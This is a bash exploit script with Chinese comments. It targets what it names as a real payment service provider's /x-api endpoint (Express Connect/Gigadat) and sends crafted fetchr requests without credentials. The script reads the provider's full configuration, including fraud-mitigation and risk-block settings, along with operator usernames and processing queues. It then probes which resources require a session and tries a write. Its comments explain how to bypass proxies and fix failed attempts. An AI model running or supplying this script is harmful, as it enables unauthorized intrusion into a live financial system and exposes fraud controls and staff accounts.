#!/usr/bin/env bash
# Express Connect (Gigadat) PSP 后台 /x-api —— fluxible-fetchr 资源未授权读取
# 用法: HOST=interac.express-connect.com bash express_connect_x_api_unauth.sh
# 前置: 无 cookie / Bearer / API key; 本机有代理时必须 --noproxy '*' 直连。
# 协议: fluxible-plugin-fetchr, xhrPath=/x-api, 请求体 resource 必须与 URL 末段同名。

HOST="${HOST:-interac.express-connect.com}"
BASE="https://${HOST}/x-api"

post() {   # $1=resource  $2=operation(默认 read)  $3=params JSON(默认 {})
  local res="$1" op="${2:-read}" params="$3"
  [ -z "$params" ] && params='{}'
  curl -sS -k --noproxy '*' --max-time 20 \
    -H 'Content-Type: application/json' \
    -H 'X-Requested-With: XMLHttpRequest' \
    --data-binary "{\"body\":{},\"context\":{},\"operation\":\"${op}\",\"params\":${params},\"resource\":\"${res}\"}" \
    -w '\n[HTTP %{http_code} / %{size_download}B]\n' \
    "${BASE}/${res}"
}

# ---- 1) 匿名读全量平台配置（期望 200, ~19KB, data[] 约 94 条）-------------
# 关注 configKey: ROUTING_PERCENTAGE / RSK1-3,6 blockEnabled / GLB 时·日限额 /
#                 PAYEE_RISK 分类参数 / CPI·ETI·RFM 金额与定时 / FRAUD_MITIGATION /
#                 WITHDRAWAL_FRAUD.campaigns / transactionDuplicateConstraintEnabled
echo '=== ConfigurationService ==='
post ConfigurationService

# ---- 2) 匿名读处理队列与运营账号 -----------------------------------------
echo '=== processPage ==='   # {"data":{"usernames":[...],"count":[...]}}
post processPage
echo '=== ecsProcessors ===' # waitingToBeProcessedRfmRfm.queueCount 等实时计数
post ecsProcessors

# ---- 3) 对照组：同协议其它资源应统一回 Unauthorized User ------------------
# 这一步是定性关键：证明是“个别资源漏配鉴权”，不是整站无鉴权。
echo '=== control: transaction ==='
post transaction read '{"id":"1"}'
echo '=== control: user ==='
post user
echo '=== control: deposit ==='
post deposit

# ---- 4) 写操作对照：update 也被会话闸拦住（本洞只读，不能改配置）----------
echo '=== control: ConfigurationService update ==='
post ConfigurationService update '{"main_group":"ZZ","groupName":"ZZ_TEST","configKey":"ZZ_TEST_KEY","configValue":"x"}'

# 判据
#   成立: HTTP 200 + {"data":[...]}，configKey/configValue 为真实业务参数
#   不成立: 500 {"output":{"message":"Unauthorized User"}} → 该资源有会话闸
#   路径错: 404 / HTML / 网关错误页
# 失败常见原因
#   * 少了 Content-Type: application/json → 网关直接 4xx
#   * resource 字段与 URL 末段不一致 → fetchr 路由不到
#   * 走了本地代理/出口 IP 不白 → 用 --noproxy '*'；ALB 按 SNI 分流，Host 用错域名会到默认站点
#   * 用 operation=update/write 期望读数据 → 只会拿到 Unauthorized User
